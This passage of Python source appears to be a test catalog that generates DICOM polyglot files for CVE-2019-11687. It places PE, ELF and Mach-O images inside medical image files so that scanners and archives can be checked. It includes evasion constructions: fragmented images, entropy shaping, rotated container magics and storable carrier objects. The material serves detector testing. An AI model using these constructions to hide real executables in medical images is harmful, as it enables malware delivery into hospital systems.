            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'TIFF',
                      'zone': 'preamble_dos_header'}
        ))

        # Test 6: Mach-O header plus its load commands in the preamble. The
        # published construction targets the Windows loader, but the preamble
        # is loader-agnostic — a scanner whose magic table stops at MZ and
        # \x7fELF misses this one entirely. Load commands have to sit
        # contiguously behind the header, so at 104 bytes this is very nearly
        # the largest Mach-O that fits a 128-byte preamble at all.
        results.append(AttackResult(
            name='cve_2019_11687_06_macho_header',
            category='cve',
            payload=CVEAttacks._polyglot_part10(
                macho_header(segment_offset=0, segment_size=0,
                             arch='arm64').ljust(128, b'\x00')),
            description='mach_header_64 and a complete LC_SEGMENT_64 in the '
                        'DICOM preamble',
            expected_behavior='Scanner should detect Mach-O signature',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'MachO',
                      'zone': 'preamble_dos_header', 'macho_arch': 'arm64'}
        ))

        # Test 7: the PE32 (x86) variant of test 1. The two Optional Header
        # layouts differ in width and field order, so a scanner that parses
        # PE32+ correctly can still walk off the end of a PE32 image.
        results.append(AttackResult(
            name='cve_2019_11687_07_pe32_private_element',
            category='cve',
            payload=CVEAttacks._pedicom(bits=32),
            description='PEDICOM with a PE32 (x86) image in a private OB element',
            expected_behavior='Scanner should detect the PE image behind the '
                              'preamble regardless of Optional Header layout',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'private_element', 'pe_bits': 32}
        ))

        # Test 8: the DOS stub half of the preamble (bytes 0x40-0x7F). It is
        # never executed in protected mode and no DICOM reader looks at it, so
        # it is 64 bytes of storage that survives a round trip through a PACS
        # while belonging to neither format's parsed structure.
        stub_marker = b'C-SCARE-STUB-ZONE:' + bytes(range(0x20, 0x40))
        results.append(AttackResult(
            name='cve_2019_11687_08_dos_stub_zone',
            category='cve',
            payload=CVEAttacks._polyglot_part10(
                dos_header(e_lfanew=0) + stub_marker.ljust(64, b'\x00')),
            description='Marker payload in the preamble DOS stub (bytes '
                        '0x40-0x7F), a region neither format parses',
            expected_behavior='PACS should zero or reject a non-empty preamble '
                              'rather than round-trip 64 attacker bytes',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'preamble_dos_stub',
                      'marker': stub_marker.decode('latin-1')}
        ))

        # Test 9: the padding tail of a Data Element. Same reachability as the
        # private-element carrier, but stealthier against inventory-style
        # defences: no new tag appears, only an existing element whose declared
        # length runs past where its value stops.
        content = b'VENDORCFG\x00'
        creator = CVEAttacks._POLYGLOT_PRIVATE_CREATOR.encode(
            implicit_vr=False, little_endian=True)
        value_start = (CVEAttacks._polyglot_head_len() +
                       len(CVEAttacks._polyglot_identity()) + len(creator) +
                       CVEAttacks._LONG_FORM_HEADER_LEN)
        pad_start = value_start + len(content)
        pe_offset = pad_start + (-pad_start % 4)
        carrier = Element(
            0x0009, 0x1002, 'UN',
            content + b'\x00' * (pe_offset - pad_start) + pe_image(pe_offset))

        results.append(AttackResult(
            name='cve_2019_11687_09_element_padding_gap',
            category='cve',
            payload=CVEAttacks._polyglot_part10(
                preamble=dos_header(pe_offset) + b'\x00' * 64,
                insert=creator + carrier.encode(implicit_vr=False,
                                                little_endian=True)),
            description='PE image hidden in the padding tail of a Data Element '
                        'whose declared length covers it',
            expected_behavior='Scanner should inspect whole element values, not '
                              'just the content up to the first padding byte',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'element_padding', 'pe_bits': 64}
        ))

        # Test 10: everything past the final Data Element. A reader stops at
        # the end of the Data Set, so this region is invisible to DICOM
        # tooling — yet it is inside the file the PE loader maps.
        head_len = CVEAttacks._polyglot_head_len()
        trailing_offset = head_len + len(CVEAttacks._polyglot_body())
        results.append(AttackResult(
            name='cve_2019_11687_10_trailing_append',
            category='cve',
            payload=CVEAttacks._polyglot_part10(
                preamble=dos_header(trailing_offset) + b'\x00' * 64,
                trailing=pe_image(trailing_offset)),
            description='PE image appended after the final Data Element, '
                        'outside the Data Set entirely',
            expected_behavior='PACS should truncate or reject bytes past the '
                              'end of the Data Set',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'trailing', 'pe_bits': 64}
        ))

        # Test 11: one PE image cut across three zones. Tests 1 and 7-10 each
        # put a whole image in one region, which is what a contiguous-byte
        # signature is written against; this one splits it along its own
        # structural seams so no run of the file contains the image. The
        # loader still reassembles it, because PointerToRawData was never
        # required to point anywhere in particular.
        fragmented, fragments = CVEAttacks._fragmented_pedicom(bits=64)
        results.append(AttackResult(
            name='cve_2019_11687_11_fragmented_zones',
            category='cve',
            payload=fragmented,
            description='PE headers, section .vend and section .tail split '
                        'across a private element, an element padding tail '
                        'and the trailing region',
            expected_behavior='Scanner should follow the section table rather '
                              'than match a contiguous image; a signature over '
                              'a whole PE will not fire on this file',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'fragmented', 'pe_bits': 64,
                      'fragments': fragments}
        ))

        # Test 12: the ELF analogue of test 1. Not a transposition of the PE
        # construction — the ELF header cannot leave offset 0, and PT_LOAD
        # wants a congruence rather than an alignment, so the payload is built
        # to ELF's rules. See CVEAttacks._elfdicom.
        results.append(AttackResult(
            name='cve_2019_11687_12_elf_private_element',
            category='cve',
            payload=CVEAttacks._elfdicom(bits=64),
            description='ELFDICOM: Elf64_Ehdr in the preamble whose e_phoff '
                        'points at a program header table and PT_LOAD segment '
                        'in a private OB element',
            expected_behavior='Scanner should follow e_phoff past the '
                              'preamble; a magic-table match on \\x7fELF alone '
                              'stops at the first 4 bytes',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'ELF',
                      'zone': 'private_element', 'elf_bits': 64}
        ))

        # Test 13: the Mach-O analogue, which relocates the least of the three.
        # Only segment contents leave the preamble; the header and load
        # commands cannot. That asymmetry is the point of shipping it.
        results.append(AttackResult(
            name='cve_2019_11687_13_macho_private_element',
            category='cve',
            payload=CVEAttacks._machodicom(arch='arm64'),
            description='Mach-O whose LC_SEGMENT_64 fileoff addresses segment '
                        'contents in a private OB element',
            expected_behavior='Scanner should walk load commands and follow '
                              'fileoff rather than stopping at the header',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'MachO',
                      'zone': 'private_element', 'macho_arch': 'arm64'}
        ))

        # Tests 14 and 15: the same construction as test 1 with its byte
        # statistics deliberately changed. A zero-filled section and a
        # zero-filled DOS stub are structurally correct and statistically
        # unmistakable — an entropy-scoring triage step separates them from
        # real images without parsing anything. These two bracket the range a
        # detector benchmark needs: ordinary read-only data, and the packed
        # profile a compressed payload would have.
        shaped = CVEAttacks._pedicom(
            bits=64, fill='strings', section_name=b'.rdata',
            section_size=0x400, stub=dos_stub())
        results.append(AttackResult(
            name='cve_2019_11687_14_low_entropy_profile',
            category='cve',
            payload=shaped,
            description="PEDICOM whose .rdata section carries string-table "
                        "content and whose DOS stub carries the usual message, "
                        "giving the file an ordinary entropy profile",
            expected_behavior='Detection should not depend on the payload '
                              'being zero-filled; this file has the histogram '
                              'of a benign image',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'private_element', 'pe_bits': 64,
                      'fill': 'strings',
                      'section_entropy': round(
                          shannon_entropy(filler('strings', 0x400)), 3)}
        ))

        results.append(AttackResult(
            name='cve_2019_11687_15_high_entropy_profile',
            category='cve',
            payload=CVEAttacks._pedicom(
                bits=64, fill='packed', section_name=b'.rsrc',
                section_size=0x1000, stub=dos_stub()),
            description='PEDICOM whose .rsrc section carries high-entropy '
                        'content, the profile of a packed or encrypted '
                        'payload',
            expected_behavior='An entropy-scoring triage step should rank this '
                              'file above the string-filled variant; both are '
                              'the same construction',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'private_element', 'pe_bits': 64,
                      'fill': 'packed',
                      'section_entropy': round(
                          shannon_entropy(filler('packed', 0x1000)), 3)}
        ))

        # Test 16: the same construction as test 1, carried by an object an
        # archive has no reason to refuse. Tests 1-15 build their own minimal
        # Part-10 file, which proves the structure and stops there — a
        # Secondary Capture with no Pixel Data and no Study/Series UID is an
        # incomplete object, so a PACS rejects it against the IOD and the
        # private element is never read. Here the payload rides a complete
        # image that still renders, so a rejection is about the executable.
        carried, carried_meta = CVEAttacks._pedicom_on_carrier(
            bits=64, fill='strings', section_name=b'.rdata')
        results.append(AttackResult(
            name='cve_2019_11687_16_pe_in_storable_image',
            category='cve',
            payload=carried,
            description='PEDICOM embedded in a complete Secondary Capture '
                        'object that still renders its image',
            expected_behavior='PACS should reject or strip the executable; a '
                              'rejection here is about the payload, not about '
                              'an incomplete object',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'private_element',
                      'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                      'sop_instance_uid': carried_meta[
                          'carrier_sop_instance_uid'],
                      'carrier': 'secondary_capture_image',
                      **carried_meta}
        ))

        # Tests 17 and 18: the length-prefixed private-tag container the V3GAS
        # talk calls SLDPLD — a magic, a 32-bit size, and a body a loader
        # would read back out. The body here is an inert marker; the framing
        # is what a scanner has to recognise.
        #
        # Two magics on purpose. The talk states the real string is generated
        # per engagement, so a detector keyed on the published literal catches
        # 17 and misses 18, while one keyed on the structure catches both.
        # Shipping only the published magic would score the weaker detector as
        # a pass.
        for suffix, name, magic in (
                ('17', 'published_magic', CVEAttacks._SLDPLD_EXAMPLE_MAGIC),
                ('18', 'rotated_magic', CVEAttacks._SLDPLD_ALTERNATE_MAGIC)):
            payload, container_meta = CVEAttacks._sldpld_on_carrier(magic)
            results.append(AttackResult(
                name=f'cve_2019_11687_{suffix}_private_tag_container_{name}',
                category='cve',
                payload=payload,
                description='Length-prefixed container (magic + uint32 size + '
                            f'body) in a private OB element, magic '
                            f'{container_meta["container_magic"]!r}',
                expected_behavior='Scanner should key on the container framing '
                                  'inside private elements, not on one literal '
                                  'magic string',
                metadata={'cve': 'CVE-2019-11687',
                          'zone': 'private_element',
                          'container_format': 'magic+len32+body',
                          'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                          'sop_instance_uid': container_meta[
                              'carrier_sop_instance_uid'],
                          'carrier': 'secondary_capture_image',
                          **container_meta}
            ))

        # Tests 19-22: ELF coverage to match the PE side, for a Linux target.
        # Until now ELF had two payloads to PE's ten, so a Linux PACS or
        # scanner was being tested against a fraction of the surface.

        # 19: the ELF32 variant of test 12. Elf32_Phdr orders its fields
        # differently from Elf64_Phdr — p_flags is last rather than second —
        # so a reader that handles one layout and assumes the other reads
        # segment permissions out of the wrong offset.
        results.append(AttackResult(
            name='cve_2019_11687_19_elf32_private_element',
            category='cve',
            payload=CVEAttacks._elfdicom(bits=32),
            description='ELFDICOM with a 32-bit ELF whose program header '
                        'table and PT_LOAD live in a private OB element',
            expected_behavior='Scanner should follow e_phoff regardless of ELF '
                              'class; Elf32_Phdr is not Elf64_Phdr with '
                              'smaller fields',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'ELF',
                      'zone': 'private_element', 'elf_bits': 32}
        ))

        # 20: ELF fragmentation, which reaches a region the PE version cannot.
        # See CVEAttacks._fragmented_elfdicom.
        elf_fragged, elf_frags = CVEAttacks._fragmented_elfdicom()
        results.append(AttackResult(
            name='cve_2019_11687_20_elf_fragmented_zones',
            category='cve',
            payload=elf_fragged,
            description='ELF split across the preamble tail, a private '
                        'element, an element padding tail and the trailing '
                        'region',
            expected_behavior='Scanner should follow the program header table '
                              'rather than match a contiguous image, and must '
                              'not assume PE alignment rules bound where an '
                              'ELF segment can sit',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'ELF',
                      'zone': 'fragmented', 'elf_bits': 64,
                      'fragments': elf_frags}
        ))

        # 21 and 22: ELF on an object a PACS will actually keep — the Linux
        # counterpart of test 16. ET_DYN ships alongside ET_EXEC because
        # modern Linux toolchains emit DICOM binaries as shared objects, and
        # file(1) reports them differently; a scanner keyed on 'ELF
        # executable' misses every DICOM on the system.
        for suffix, name, elf_type in (
                ('21', 'elf_in_storable_image', ELF_TYPE_EXEC),
                ('22', 'elf_pie_in_storable_image', ELF_TYPE_DYN)):
            carried_elf, elf_meta = CVEAttacks._elfdicom_on_carrier(
                elf_type=elf_type)
            results.append(AttackResult(
                name=f'cve_2019_11687_{suffix}_{name}',
                category='cve',
                payload=carried_elf,
                description=f'ELFDICOM ({elf_meta["elf_type"]}) embedded in a '
                            'complete Secondary Capture object that still '
                            'renders its image',
                expected_behavior='PACS should reject or strip the executable; '
                                  'a rejection here is about the payload, not '
                                  'about an incomplete object',
                metadata={'cve': 'CVE-2019-11687', 'polyglot': 'ELF',
                          'zone': 'private_element',
                          'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                          'sop_instance_uid': elf_meta[
                              'carrier_sop_instance_uid'],
                          'carrier': 'secondary_capture_image',
                          **elf_meta}
            ))

        # Test 23: the construction exactly as the paper documents it, with
        # the carrier at (0009,0000) and no private creator. See
        # CVEAttacks._pedicom_published_tag for why the rest of the catalog
        # deviates and why this one does not.
        results.append(AttackResult(
            name='cve_2019_11687_23_published_group_length_tag',
            category='cve',
            payload=CVEAttacks._pedicom_published_tag(),
            description='PEDICOM whose PE image sits in (0009,0000) with no '
                        'private creator, matching the published reference '
                        'implementation',
            expected_behavior='Scanner should inspect private-group values '
                              'whatever element number they use, and a '
                              'validator should flag an OB value in a Group '
                              'Length tag',
            metadata={'cve': 'CVE-2019-11687', 'polyglot': 'PE',
                      'zone': 'private_element', 'pe_bits': 64,
                      'private_tag': '(0009,0000)',
                      'conformance': 'non-conformant-by-design',
                      'bug_class': 'group-length-tag-as-carrier'}
        ))

        # Where each payload keeps its foreign content.
        #
        # This is a property of the payload, not of any transport. Content
        # inside a Data Element travels on anything that moves DICOM objects.
        # Content in the 128-byte preamble, or past the final Data Element,
        # only travels on something that moves whole *files*: PS3.10 puts both
        # regions outside the Data Set, so DIMSE C-STORE leaves them behind
        # and the receiver writes its own preamble, while DICOMweb STOW-RS
        # posts instances as application/dicom and carries them intact.
        #
        # Measured against a pynetdicom Storage SCP rather than assumed: every
        # payload whose content lives in the preamble or the trailing region
        # arrives as an ordinary object with nothing in it, and the fragmented
        # ones do not decode as a Data Set at all. Which means, plainly: no
        # executable polyglot survives C-STORE as a loadable image, because
        # MZ, \x7fELF and the Mach-O magic all sit at offset 0 and e_lfanew at
        # 0x3C.
        #
        # transport.survives() combines this with what a transport carries, so
        # adding a transport does not mean re-tagging the catalog — which is
        # exactly what the old per-payload 'survives_cstore' flag would have
        # required.
        IN_DATA_SET = {'private_element', 'element_padding'}
        for result in results:
            result.metadata['payload_region'] = (
                REGION_DATA_SET if result.metadata.get('zone') in IN_DATA_SET
                else REGION_WHOLE_FILE)
            # Every payload here asks an archive the same question, and the
            # answer that matters is "yes" — the premise of CVE-2019-11687 is
            # that a PACS keeps a file which is also an executable. Whether
            # acceptance is *scorable* depends on whether the mechanism
            # reached the archive at all, which only the transport knows.
            result.metadata.setdefault('finding_on',
                                       ProtocolMonitor.FINDING_ON_STORE)

        return results
